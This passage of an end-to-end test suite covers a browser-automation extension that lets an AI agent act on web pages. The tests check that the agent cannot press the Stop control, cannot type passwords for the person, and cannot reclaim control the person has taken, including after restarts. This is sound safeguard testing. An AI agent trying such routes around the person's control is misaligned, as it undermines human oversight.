  }, { timeout: 3000, what: 'the key label on the page' });
  assert.equal(label, 'press Escape');
  const pressed = await pressing;
  assert.equal(pressed.ok, true, pressed.summary);
  assert.equal(pressed.evidence.input, 'trusted', 'a visible tab keeps trusted key input');
});

e2e('a pending approval marks its target on the page until the person decides', async () => {
  await go('form.html');
  await activate('form.html');
  const ask = await call('element_click', { target: { name: 'Submit Registration' } });
  assert.equal(ask.error?.code, 'USER_CONFIRMATION_REQUIRED');
  assert.notEqual(await overlayText('form.html', 'data-browserzap-approval'), null,
    'the ring is drawn while the approval is pending');
  await approveInPanel(ask.approvalId);
  await until(async () => (await overlayText('form.html', 'data-browserzap-approval')) === null, {
    what: 'the ring to go once the person decided',
  });
});

e2e('the agent-in-control indicator shows while acting and is gone before a screenshot', async () => {
  await go('ambiguous.html');
  await activate('ambiguous.html');
  const clicked = await call('element_click', {
    target: { name: 'Continue', within: 'Billing account' },
    expect: { text: 'Billing account -> Continue' },
  });
  assert.equal(clicked.ok, true, clicked.summary);
  assert.equal(await page('ambiguous.html', `!!document.querySelector('[data-browserzap-control]')`), true,
    'the indicator is up while the session acts');

  // The page sees only an empty host: the pill and its Stop button live in a
  // closed shadow root, so nothing can name them in a snapshot or a target.
  const pill = await overlayText('ambiguous.html', 'data-browserzap-control');
  assert.match(pill, /BrowserZap · agent working/);
  assert.match(pill, /Stop/);
  const snapshot = await call('page_inspect', {});
  assert.equal(JSON.stringify(snapshot.snapshot).includes('agent working'), false, 'the indicator is not in the snapshot');
  assert.equal(snapshot.snapshot.elements.some((el) => /^(stop|browserzap)/i.test(el.name)), false, 'no element is named Stop');
  const stopTarget = await call('element_click', { target: { name: 'Stop' } });
  assert.equal(stopTarget.error?.code, 'TARGET_NOT_FOUND', 'an agent cannot click Stop');

  const shot = await call('screenshot_capture', {});
  assert.equal(shot.ok, true, shot.summary);
  assert.equal(await page('ambiguous.html',
    `document.querySelectorAll('[data-browserzap-control],[data-browserzap-cursor]').length`), 0,
    'nothing is left for the screenshot to show');
});

e2e('the overlays never count as a page change', async () => {
  await go('ambiguous.html');
  await activate('ambiguous.html');
  // A clone has no listener: the click itself changes nothing, so the only DOM
  // activity left is BrowserZap drawing and removing its own overlays.
  await page('ambiguous.html', `(() => {
    const old = document.getElementById('billing-continue');
    old.replaceWith(old.cloneNode(true));
    window.__bzMutations = { overlay: 0, page: 0 };
    const isOverlay = (node) => node && node.nodeType === 1 && node.hasAttribute &&
      (node.hasAttribute('data-browserzap-cursor') || node.hasAttribute('data-browserzap-control'));
    new MutationObserver((records) => {
      for (const record of records) {
        if (record.type !== 'childList') { window.__bzMutations.page += 1; continue; }
        for (const node of record.addedNodes) window.__bzMutations[isOverlay(node) ? 'overlay' : 'page'] += 1;
        for (const node of record.removedNodes) window.__bzMutations[isOverlay(node) ? 'overlay' : 'page'] += 1;
      }
    }).observe(document, { subtree: true, childList: true, attributes: true, characterData: true });
    return true;
  })()`);
  const noop = await call('element_click', { target: { name: 'Continue', within: 'Billing account' } });
  assert.equal(noop.ok, true, noop.summary);
  assert.equal(noop.evidence.noObservableChange, true, 'the overlays are not a page change');
  const counts = JSON.parse(await page('ambiguous.html', `JSON.stringify(window.__bzMutations)`));
  const hosts = JSON.parse(await page('ambiguous.html', `JSON.stringify({
    cursor: document.querySelectorAll('[data-browserzap-cursor]').length,
    control: document.querySelectorAll('[data-browserzap-control]').length,
  })`));
  // The cursor host stays up between actions now, so a node is only added when
  // one is not already there; what matters is that overlays were drawn and that
  // none of their churn counted as the page changing.
  assert.ok(counts.overlay >= 1, `the overlay hosts were drawn (${counts.overlay} nodes, ${JSON.stringify(hosts)})`);
  assert.equal(hosts.cursor, 1, 'the cursor is drawn for the no-op click');
  assert.equal(counts.page, 0, 'the overlays touched nothing else on the page');
});

e2e('Stop on the page: a script cannot press it, the person can, and the agent is stopped', async () => {
  await go('form.html');
  await activate('form.html');
  const waiting = call('wait_for_state', { text: 'a page that never appears', timeoutMs: 8000 });
  try {
    await until(() => page('form.html', `!!document.querySelector('[data-browserzap-control]')`), { what: 'the control indicator' });
    const pill = await until(() => stack.overlays('form.html', ({ tree, call: callNode }) => {
      const host = findNode(tree, (node) => Object.hasOwn(node.attrs, 'data-browserzap-control'));
      if (!host) return null;
      const button = findNode(host, (node) => node.nodeName === 'BUTTON');
      if (!button) return null;
      return callNode(button.backendNodeId, `function () {
        const rect = this.getBoundingClientRect();
        return { x: rect.left + rect.width / 2, y: rect.top + rect.height / 2 };
      }`).then((point) => ({ ...point, backendNodeId: button.backendNodeId }));
    }), { what: 'the Stop button' });

    // The pill is the topmost thing at that point, so a real click reaches it.
    assert.equal(await page('form.html', `(() => {
      const hit = document.elementFromPoint(${pill.x}, ${pill.y});
      return !!hit && hit.hasAttribute('data-browserzap-control');
    })()`), true, 'the pill is hit-testable');

    // A script pressing the real button: isTrusted is false, so nothing happens.
    await stack.overlays('form.html', ({ call: callNode }) => callNode(pill.backendNodeId, 'function () { this.click(); }'));
    const early = await Promise.race([waiting.then(() => 'settled'), sleep(600).then(() => 'running')]);
    assert.equal(early, 'running', 'an untrusted click does nothing');

    await stack.clickAt('form.html', pill.x, pill.y);
    const stopped = await waiting;
    assert.equal(stopped.ok, false);
    assert.equal(stopped.error.code, 'CANCELLED', 'the in-flight action was cancelled');
    const locked = await call('page_inspect', {});
    assert.equal(locked.error?.code, 'USER_ACTION_REQUIRED');
    assert.equal(locked.state, 'needs_user');
    await until(() => page('form.html', `!document.querySelector('[data-browserzap-control]')`), {
      what: 'the indicator to go when the user takes control',
    });
  } finally {
    await handBackWithModeButton();
  }
});

e2e('a control under the Stop pill is still the agent\'s target, and clicking it never presses Stop', async () => {
  await go('ambiguous.html');
  await activate('ambiguous.html');
  const shown = await call('page_inspect', {});
  assert.equal(shown.ok, true, shown.summary);
  const pill = await until(() => stack.overlays('ambiguous.html', ({ tree, call: callNode }) => {
    const host = findNode(tree, (node) => Object.hasOwn(node.attrs, 'data-browserzap-control'));
    const button = host && findNode(host, (node) => node.nodeName === 'BUTTON');
    if (!button) return null;
    return callNode(button.backendNodeId, `function () {
      const rect = this.getBoundingClientRect();
      return { left: rect.left, top: rect.top, width: rect.width, height: rect.height };
    }`);
  }), { what: 'the Stop pill' });

  // Pin a real control exactly under the pill: the worst case for both the hit
  // test (our overlay must not count as "covered") and Stop (the agent's own
  // click lands on the pill's pixels).
  await page('ambiguous.html', `(() => {
    const button = document.getElementById('cancel-button');
    button.style.cssText = 'position: fixed; left: ${pill.left}px; top: ${pill.top}px; ' +
      'width: ${pill.width}px; height: ${pill.height}px; margin: 0; z-index: 5;';
    return true;
  })()`);
  const clicked = await call('element_click', { target: { name: 'Cancel' }, expect: { text: 'Cancel path -> Cancel' } });
  assert.equal(clicked.ok, true, clicked.summary);
  assert.equal(clicked.evidence.clickVia, 'trusted');
  assert.match(await page('ambiguous.html', `document.getElementById('click-log').textContent`), /Cancel path -> Cancel/,
    'the click reached the page, not the pill');

  // The session was not stopped: the agent can still act.
  const after = await call('page_inspect', {});
  assert.equal(after.ok, true, 'Stop was not pressed');
});

// ─── Hand-off prompt: the refused sensitive fill, and task_pause ─────────────

e2e('a refused password fill asks the person on the page, rings the field and focuses it', async () => {
  await go('form.html');
  await activate('form.html');
  const marker = 'HandoffMarker-9182';
  const refused = await call('field_fill', { target: { label: 'Password' }, value: marker });
  assert.equal(refused.ok, false);
  assert.equal(refused.state, 'needs_user');
  assert.equal(refused.error.code, 'USER_ACTION_REQUIRED');
  assert.match(String(refused.pauseId), /^[0-9a-f-]{36}$/, 'the refusal carries the hand-off id');
  assert.match(refused.nextAction, /task_resume/, 'the agent is told to wait for the person');
  assert.equal(JSON.stringify(refused).includes(marker), false, 'the offered value is never echoed');

  const card = await until(() => handoffOverlay('form.html'), { what: 'the Your-turn prompt' });
  assert.match(card.text, /Your turn/);
  assert.match(card.text, /type your password/, 'the wording names the kind of field');
  assert.match(card.text, /Done/);
  assert.match(card.text, /Don't submit the form/, 'the card says what comes after typing (K-9)');
  assert.equal(card.text.includes(marker), false, 'the prompt never shows a value');
  assert.ok(card.done, 'the Done button is drawn');

  // The field is ringed and already focused, so the person can type at once.
  const field = JSON.parse(await page('form.html', `(() => {
    const el = document.getElementById('password');
    const rect = el.getBoundingClientRect();
    return JSON.stringify({ x: rect.left, y: rect.top, width: rect.width, height: rect.height,
      focused: document.activeElement === el });
  })()`));
  assert.equal(field.focused, true, 'the field is focused for the person');
  assert.ok(card.ring, 'a ring marks the field');
  assert.notEqual(card.ring.opacity, '0', 'the ring is visible');
  assert.ok(Math.abs(card.ring.x - field.x) < 12 && Math.abs(card.ring.width - field.width) < 24,
    `the ring is on the field (ring ${JSON.stringify(card.ring)}, field ${JSON.stringify(field)})`);

  // The page sees an empty host: no script can read or name the prompt.
  assert.equal(await page('form.html', `document.querySelector('[data-browserzap-handoff]').childNodes.length`), 0);
  assert.equal(await page('form.html', `document.body.innerText.includes('Your turn')`), false);

  // The side panel asks in the same words.
  assert.match(await until(() => stack.panelEval(`(() => {
    const alert = document.querySelector('.user-action-alert');
    return alert ? alert.innerText : null;
  })()`), { what: 'the side-panel hand-off' }), /type your password/);

  // The agent is locked out until the person is done.
  const locked = await call('page_inspect', {});
  assert.equal(locked.error?.code, 'USER_ACTION_REQUIRED');

  // The person types it themselves and hands back in the side panel. The field
  // is now filled, and task_resume says so as a boolean — never the value.
  await stack.userInput('form.html', [{ type: 'fixture-password' }]);
  assert.equal(await page('form.html', `document.getElementById('password').value`), 'fixture-password');
  await handBackInPanel('typed it');
  const resumed = await call('task_resume', { waitMs: 5000 });
  assert.equal(resumed.ok, true, resumed.summary);
  assert.equal(resumed.evidence.fieldFilled, true, 'the field is now filled');
  assert.equal(JSON.stringify(resumed).includes('fixture-password'), false, 'never the value');
  await until(async () => (await handoffOverlay('form.html')) === null, { what: 'the prompt to go' });

  // Nothing anywhere showed the value.
  const panelLog = await stack.panelEval(`document.getElementById('action-log').innerText`);
  assert.equal(panelLog.includes(marker), false, 'the side-panel log never shows it');
  assert.equal(panelLog.includes('fixture-password'), false);
  assert.equal(mcp.stderr().includes(marker), false, 'the MCP log never shows it');
});

e2e('Done on the page: a script cannot press it, the person can, and control comes back', async () => {
  await go('form.html');
  await activate('form.html');
  const refused = await call('field_fill', { target: { label: 'Password' }, value: 'DoneMarker-1' });
  assert.equal(refused.state, 'needs_user');
  const card = await until(() => handoffOverlay('form.html'), { what: 'the Done button' });

  // A script pressing the real button: isTrusted is false, so nothing happens.
  await stack.overlays('form.html', ({ call: callNode }) => callNode(card.done.backendNodeId, 'function () { this.click(); }'));
  const early = await call('task_resume', { waitMs: 800 });
  assert.equal(early.state, 'needs_user', 'an untrusted click does nothing');
  assert.ok(await handoffOverlay('form.html'), 'the prompt is still up');

  // A real click from the person hands control back — the same path as the
  // side panel's button.
  await stack.clickAt('form.html', card.done.x, card.done.y);
  const resumed = await until(async () => {
    const result = await call('task_resume', { waitMs: 5000 });
    return result.ok ? result : null;
  }, { what: 'the agent to get control back' });
  assert.match(resumed.summary, /handed control back/);
  assert.equal(resumed.evidence.fieldFilled, false, 'the field still looks empty');
  assert.match(resumed.nextAction, /page_inspect/);
  await until(async () => (await handoffOverlay('form.html')) === null, { what: 'the prompt to go' });
  const after = await call('page_inspect', {});
  assert.equal(after.ok, true, 'the agent can act again');
});

e2e('the hand-off prompt survives a login redirect and says the page changed; Done still hands back', async () => {
  await go('form.html');
  await activate('form.html');
  const refused = await call('field_fill', { target: { label: 'Password' }, value: 'RedirectMarker-1' });
  assert.equal(refused.state, 'needs_user');
  const before = await until(() => handoffOverlay('form.html'), { what: 'the prompt before the redirect' });
  // The card says what comes after typing, and not to submit the form (K-9).
  assert.match(before.text, /Don't submit the form/);

  // The person submits the form themselves: the document is replaced, and
  // everything drawn on the old one went with it. The new card says so.
  await page('form.html', `document.getElementById('registration-form').requestSubmit()`);
  await until(() => stack.pageEval('submit-result.html', `location.pathname === '/submit-result.html'`), {
    what: 'the redirect the person caused',
  });
  const redrawn = await until(() => handoffOverlay('submit-result.html'), { what: 'the prompt on the new page' });
  assert.match(redrawn.text, /type your password/);
  assert.match(redrawn.text, /page changed/, 'the card says the page moved under the hand-off');
  assert.match(redrawn.text, /Done/, 'and that Done still hands back');
  assert.ok(redrawn.done, 'Done is there on the new document too');

  // Done on the card on the new page — not the side panel — hands control back.
  await stack.clickAt('submit-result.html', redrawn.done.x, redrawn.done.y);
  const resumed = await until(async () => {
    const result = await call('task_resume', { waitMs: 5000 });
    return result.ok ? result : null;
  }, { what: 'the agent to get control back after the page moved' });
  assert.match(resumed.summary, /handed control back/);
  assert.equal(resumed.evidence.navigated, true, 'the hand-off saw the redirect');
  assert.equal(resumed.evidence.urlChanged, true);
  await until(async () => (await handoffOverlay('submit-result.html')) === null, { what: 'the prompt to go' });

  // After the hand-back nothing of ours is left for a screenshot to show.
  const shot = await call('screenshot_capture', {});
  assert.equal(shot.ok, true, shot.summary);
  assert.equal(await page('submit-result.html',
    `document.querySelectorAll('[data-browserzap-handoff],[data-browserzap-cursor],[data-browserzap-control]').length`), 0);
});

e2e('task_pause asks on the page too, with its own message and no field ring', async () => {
  await go('captcha.html');
  await activate('captcha.html');
  const pause = await call('task_pause', { message: 'Please complete the verification on this page.' });
  assert.equal(pause.state, 'needs_user');
  const card = await until(() => handoffOverlay('captcha.html'), { what: 'the pause prompt' });
  assert.match(card.text, /Your turn/);
  assert.match(card.text, /complete the verification/);
  assert.equal(card.ring, null, 'no field is ringed when the step names none');
  assert.ok(card.done);

  await handBackInPanel();
  const resumed = await call('task_resume', { waitMs: 5000 });
  assert.equal(resumed.ok, true, resumed.summary);
  await until(async () => (await handoffOverlay('captcha.html')) === null, { what: 'the prompt to go' });
});

// ─── Who has control (SEC-H4, SEC-H10) ───────────────────────────────────────

/**
 * The next agent call after the service worker was stopped. The extension's socket to the bridge goes with the worker and
 * comes back when the new one starts, so the first answers may be "not connected": wait for the first real one.
 */
async function firstCallAfterRestart(tool, args = {}) {
  return until(async () => {
    const answer = await call(tool, args);
    return ['EXTENSION_NOT_CONNECTED', 'BRIDGE_DISCONNECTED'].includes(answer.error?.code) ? null : answer;
  }, { timeout: 20000, interval: 200, what: 'the restarted extension to answer an agent call' });
}

/** The person presses "Take over" in the side panel. */
async function takeOverInPanel() {
  await until(() => stack.panelEval(`!!document.querySelector('.mode-btn[data-mode="user"]')`), { what: 'the Take over button' });
  await stack.panelEval(`document.querySelector('.mode-btn[data-mode="user"]').click()`);
}
async function handBackWithModeButton() {
  // The person never got control: the test failed before that, and its own error is the one to show.
  if (await stack.panelEval(`!!document.querySelector('.mode-btn[data-mode="user"]')`)
    && (await call('page_inspect', {})).error?.code !== 'USER_ACTION_REQUIRED') return;
  await until(() => stack.panelEval(`!!document.querySelector('.mode-btn[data-mode="collaborative"]')`), { what: 'the Hand back button' });
  await stack.panelEval(`document.querySelector('.mode-btn[data-mode="collaborative"]').click()`);
  await until(async () => (await call('page_inspect', {})).ok === true, { timeout: 10000, what: 'the agent to get control back' });
}

e2e("SEC-H4: while the person has control, the agent's task_pause is refused and opens no hand-off to hand control back with", async () => {
  await go('captcha.html');
  await activate('captcha.html');
  await takeOverInPanel();
  try {
    await until(async () => (await call('page_inspect', {})).error?.code === 'USER_ACTION_REQUIRED', { what: 'the agent to be locked out' });
    const pause = await call('task_pause', { message: 'Hand it back, please.' });
    assert.equal(pause.ok, false, JSON.stringify(pause));
    assert.equal(pause.error?.code, 'USER_ACTION_REQUIRED', 'the person has control: the agent cannot start a hand-off of its own');
    await sleep(500);
    assert.equal(await handoffOverlay('captcha.html'), null, 'no Your-turn prompt (and no Done button) was drawn');
    assert.equal(await stack.panelEval(`!!document.querySelector('.user-done-btn')`), false, 'no hand-back button in the panel either');
    // Still the person's: nothing the agent sent has given control back.
    assert.equal((await call('page_inspect', {})).error?.code, 'USER_ACTION_REQUIRED');
  } finally {
    await handBackWithModeButton();
  }
});

e2e("SEC-H4: an agent's own task_pause still opens its hand-off (a refused sensitive fill, then task_pause)", async () => {
  await go('form.html');
  await activate('form.html');
  const refused = await call('field_fill', { target: { label: 'Password' }, value: 'never-typed-by-us' });
  assert.equal(refused.state, 'needs_user');
  // The agent asks again, in its own words, while its hand-off is open: allowed, and the prompt stays.
  const pause = await call('task_pause', { message: 'Still waiting for you.' });
  assert.notEqual(pause.error?.code, 'USER_ACTION_REQUIRED', JSON.stringify(pause));
  assert.ok(await until(() => handoffOverlay('form.html'), { what: 'the prompt still on the page' }));
  await handBackInPanel('done');
  // The agent collects the hand-back (a finished hand-off stays open until task_resume reads it).
  const resumed = await call('task_resume', { waitMs: 5000 });
  assert.equal(resumed.ok, true, resumed.summary);
  await until(async () => (await call('page_inspect', {})).ok === true, { timeout: 10000, what: 'the agent to get control back' });
});

e2e('SEC-H10: a person who took control still has it after the service worker restarts', async () => {
  await go('form.html');
  await activate('form.html');
  await takeOverInPanel();
  try {
    await until(async () => (await call('page_inspect', {})).error?.code === 'USER_ACTION_REQUIRED', { what: 'the agent to be locked out' });
    await stack.suspendServiceWorker();
    // The very next call reaches a new worker: it must read the stored control before it decides anything.
    const after = await firstCallAfterRestart('page_inspect');
    assert.equal(after.error?.code, 'USER_ACTION_REQUIRED', `a restarted worker gave the tab back to the agent: ${JSON.stringify(after)}`);
    const click = await call('element_click', { target: { name: 'Submit Registration' } });
    assert.equal(click.error?.code, 'USER_ACTION_REQUIRED', 'and it cannot act on the page either');
  } finally {
    await handBackWithModeButton();
  }
});

e2e('SEC-H10: an open hand-off survives a service-worker restart: still asking, and Done still hands control back', async () => {
  await go('form.html');
  await activate('form.html');
  const refused = await call('field_fill', { target: { label: 'Password' }, value: 'never-typed-by-us' });
  assert.equal(refused.state, 'needs_user');
  await until(() => handoffOverlay('form.html'), { what: 'the Your-turn prompt' });
  await stack.suspendServiceWorker();
  const locked = await firstCallAfterRestart('page_inspect');
  assert.equal(locked.error?.code, 'USER_ACTION_REQUIRED', `the hand-off was forgotten: ${JSON.stringify(locked)}`);
  await until(() => stack.panelEval(`!!document.querySelector('.user-done-btn')`), { what: 'the panel still offering the hand-back' });
  await handBackInPanel('typed it');
  const resumed = await call('task_resume', { waitMs: 5000 });
  assert.equal(resumed.ok, true, resumed.summary);
  await until(async () => (await call('page_inspect', {})).ok === true, { timeout: 15000, what: 'the agent to get control back after Done' });
});

// ─── SEC-M9: the ring follows its element under "reduce motion"; headings behind a modal; our own hosts ─────

e2e('SEC-M9: with reduced motion the approval ring still follows its element when the page scrolls', async () => {
  await go('form.html');
  await activate('form.html');
  await page('form.html', `document.body.style.paddingBottom = '3000px'; window.scrollTo(0, 0); true`);
  const reduced = await call('page_emulate', { reducedMotion: 'reduce' });
  assert.equal(reduced.ok, true, reduced.summary);
  try {
    assert.equal(await page('form.html', `matchMedia('(prefers-reduced-motion: reduce)').matches`), true, 'reduced motion is on');
    const snap = await call('page_inspect', { includeText: false });
    const ref = snap.snapshot.elements.find((e) => e.name === 'Full name').ref;
    assert.equal((await engineOp('form.html', 'indicator', { phase: 'ring', ref })).ok, true);
    const ringTop = () => stack.overlays('form.html', ({ tree, call: callNode }) => {
      const host = findNode(tree, (node) => Object.hasOwn(node.attrs, 'data-browserzap-approval'));
      // The ring's frame is the first <div> inside the host's shadow root (not the host itself).
      const frame = host && findNode({ nodeType: 9, children: host.children }, (node) => node.nodeName === 'DIV');
      return frame ? callNode(frame.backendNodeId, 'function () { return this.getBoundingClientRect().top; }') : null;
    });
    const elementTop = () => page('form.html', `document.getElementById('full-name').getBoundingClientRect().top`);
    const before = await until(async () => ringTop(), { what: 'the ring drawn' });
    assert.ok(Math.abs(before - ((await elementTop()) - 3)) < 4, 'the ring sits on the field');
    await page('form.html', `window.scrollBy(0, 140); true`);
    await until(async () => Math.abs((await ringTop()) - ((await elementTop()) - 3)) < 4, { what: 'the ring to follow the field after a scroll under reduced motion' });
    assert.ok(Math.abs(before - (await ringTop()) - 140) < 6, 'it moved with the page');
    await engineOp('form.html', 'indicator', { phase: 'ringHide' });
  } finally {
    await call('page_emulate', { reset: true });
    await page('form.html', `document.body.style.paddingBottom = ''; window.scrollTo(0, 0); true`);
  }
});

e2e('SEC-M9: page_inspect lists no heading from the page behind an open modal', async () => {
  await go('form.html');
  await page('form.html', `(() => {
    const h = document.createElement('h2'); h.id = 'behind-heading'; h.textContent = 'Heading behind the dialog'; document.body.prepend(h);
    const dialog = document.createElement('div');
    dialog.setAttribute('role', 'dialog'); dialog.setAttribute('aria-modal', 'true'); dialog.setAttribute('aria-label', 'Confirm');
    dialog.innerHTML = '<h2>Dialog heading</h2><button id="dialog-ok">OK</button>';
    document.body.append(dialog);
    return true;
  })()`);
  try {
    const snap = await call('page_inspect', { includeText: false });
    const text = JSON.stringify(snap.snapshot.headings ?? []);
    assert.match(text, /Dialog heading/, text);
    assert.doesNotMatch(text, /Heading behind the dialog/, 'the page behind the modal is out of reach, headings too');
  } finally {
    await page('form.html', `document.getElementById('behind-heading')?.remove(); document.querySelector('[role="dialog"]')?.remove(); true`);
  }
});

e2e('BUG-H3: the hand-off prompt (an alertdialog) is not a page dialog: a role query for it finds nothing', async () => {
  await go('form.html');
  await activate('form.html');
  const refused = await call('field_fill', { target: { label: 'Password' }, value: 'never-typed-by-us' });
  assert.equal(refused.state, 'needs_user');
  try {
    assert.ok(await until(() => handoffOverlay('form.html'), { what: 'the Your-turn prompt (role alertdialog) on the page' }));
    // The prompt's host carries role="alertdialog": a target by that role must not resolve to it, or a "dialog appeared"
    // wait could be satisfied by our own prompt.
    const found = await engineOp('form.html', 'resolve', { target: { role: 'alertdialog' } });
    assert.equal(found.ok, false, `resolve matched something: ${JSON.stringify(found).slice(0, 300)}`);
    assert.equal(found.code, 'TARGET_NOT_FOUND');
  } finally {
    await handBackInPanel('done');
    await until(async () => (await call('page_inspect', {})).ok === true, { timeout: 10000, what: 'the agent to get control back' });
  }
});

// ─── Live cursor: parked, and a caret where the agent is typing ──────────────

e2e("in a text field the arrow steps away (the field's own caret shows), and it comes back for a click", async () => {
  await go('form.html');
  await activate('form.html');
  const filled = await call('field_fill', { target: { label: 'Full name' }, value: 'Cursor Test' });
  assert.equal(filled.ok, true, filled.summary);

  // Typing: nothing of ours is drawn over the field — the browser's own caret
  // already blinks there (owner, 2026-11-02). No arrow, and no drawn caret.
  await sleep(1200);
  assert.equal(await cursorMarker('form.html'), null, 'no marker is drawn while the agent types in a field');

  // Focus moving to something that is not a text field shows the arrow again.
  // (A fill toggles the checkbox without the approval a click on its label needs.)
  const toggled = await fillTerms();
  assert.equal(toggled.ok, true, toggled.summary);
  assert.equal(toggled.evidence.verified, true);
  const arrow = await until(async () => {
    const marker = await cursorMarker('form.html');
    return marker?.kind === 'arrow' ? marker : null;
  }, { what: 'the arrow after a choice' });
  assert.equal(arrow.kind, 'arrow', 'a click is never drawn as a caret');

  // The arrow stays parked after the session goes idle (the indicator fades after 1.5 s).
  await sleep(2500);
  assert.ok(await cursorMarker('form.html'), 'the arrow is still on the page while the session is idle');
});

e2e('a cursor left by an earlier engine (extension reloaded, page kept open) is removed, never shown twice', async () => {
  await go('form.html');
  await activate('form.html');
  // What an extension reload leaves behind: the old engine's host, frozen.
  await stack.pageEval('form.html', `(() => {
    const stale = document.createElement('div');
    stale.setAttribute('data-browserzap-cursor', '');
    stale.textContent = 'stale';
    document.documentElement.appendChild(stale);
  })()`);
  const toggled = await fillTerms();
  assert.equal(toggled.ok, true, toggled.summary);
  await until(async () => (await stack.pageEval('form.html', `document.querySelectorAll('[data-browserzap-cursor]').length`)) === 1,
    { what: 'one cursor host' });
  assert.equal(await stack.pageEval('form.html', `[...document.querySelectorAll('[data-browserzap-cursor]')].some((el) => el.textContent === 'stale')`), false,
    'the stale copy is gone');
});

e2e('the parked arrow scrolls with the page, so it stays on the element it acted on', async () => {
  await go('form.html');
  await activate('form.html');
  await stack.pageEval('form.html', `document.body.style.minHeight = '5000px'`);
  const toggled = await fillTerms();
  assert.equal(toggled.ok, true, toggled.summary);
  const before = await until(async () => {
    const marker = await cursorMarker('form.html');
    return marker?.kind === 'arrow' ? marker : null;
  }, { what: 'the arrow after a choice' });

  await stack.pageEval('form.html', `window.scrollBy(0, 120)`);
  const after = await until(async () => {
    const marker = await cursorMarker('form.html');
    return marker && Math.abs((before.y - marker.y) - 120) <= 2 ? marker : null;
  }, { what: 'the arrow moving up with the page' });
  assert.ok(Math.abs(after.x - before.x) <= 2, 'a vertical scroll does not move it sideways');
});

// ─── Disconnect and reconnect (keep last: it restarts the bridge) ────────────

e2e('bridge restart: clear disconnected error, then automatic recovery', async () => {
  const lastTransition = () => stack.panelEval(`chrome.runtime.sendMessage({ source: 'sidepanel', type: 'get_state' })
    .then(s => s.actionLog.filter(e => e.action === 'Disconnected from bridge' || e.action === 'Connected to bridge').at(-1)?.action)`);
  await stack.stopBridge();
  const down = await call('browser_status', {});
  assert.equal(down.ok, false);
  assert.equal(down.error.code, 'BRIDGE_DISCONNECTED');
  assert.ok(down.nextAction);
  await until(async () => (await lastTransition()) === 'Disconnected from bridge', { what: 'worker observed disconnect' });

  await stack.restartBridge();
  const up = await until(async () => {
    const s = await call('browser_status', {});
    return s.ok && s.evidence.extension === 'connected' ? s : null;
  }, { timeout: 20000, interval: 500, what: 'reconnect after bridge restart' });
  assert.equal(up.ok, true);
  assert.equal(await lastTransition(), 'Connected to bridge');
  await go('about.html');
});

e2e('Chat keeps an inspected tool expanded and Log survives clearing Chat', async () => {
  const ui = stack.panelEval;
  await ui("document.getElementById('workspace-tab-activity').click()");
  await ui("document.getElementById('clear-log-btn')?.click()");
  await go('form.html');
  const selector = '#action-log details.log-entry';
  await until(() => ui(`!!document.querySelector('${selector} summary')`), { what: 'a tool summary in Chat' });
  await ui(`document.querySelector('${selector} summary').focus()`);
  await stack.userInput('sidepanel.html', [{ key: 'Enter' }]);
  await until(() => ui(`!!document.querySelector('${selector}[open]')`), { what: 'keyboard expanded tool' });
  for (let i = 0; i < 4; i++) await call('page_inspect', {});
  await until(() => ui(`document.querySelectorAll('${selector}').length >= 5`), { what: 'new steps beside the inspected step' });
  assert.equal(await ui(`document.activeElement.closest('details')?.open`), true);
  await ui("document.getElementById('clear-log-btn').click()");
  await until(() => ui(`!document.querySelector('${selector}')`), { what: 'Chat cleared' });
  assert.deepEqual(await ui("chrome.storage.session.get('bz_sent_any').then(s => s.bz_sent_any)"), []);
  await ui("document.getElementById('workspace-tab-events').click()");
  await until(() => ui("!!document.querySelector('#events-panel details .success')"), { what: 'live log remains' });
  await ui("document.querySelector('#events-panel input').click()");
  await until(() => ui("!document.querySelector('#events-panel details .success')"), { what: 'successful events filtered' });
});

e2e('a help accordion that turns into a same-name submitter is stale before a press', async () => {
  await go('choices.html');
  await page('choices.html', `document.body.innerHTML =
    '<form method="post"><h3><button type="button" aria-expanded="false" aria-controls="answer">How can I pay?</button></h3><div id="answer" hidden>Help</div></form>'`);
  const resolved = await engineOp('choices.html', 'resolve', { target: { name: 'How can I pay?' }, purpose: 'click' });
  assert.equal(resolved.risk, 'reversible');
  await page('choices.html', `document.querySelector('button').type = 'submit'`);
  for (const op of ['hitCheck', 'click']) {
    const result = await engineOp('choices.html', op, { ref: resolved.ref, expectedRisk: resolved.risk, point: resolved.point });
    assert.equal(result.code, 'STALE_SNAPSHOT', op);
  }
});
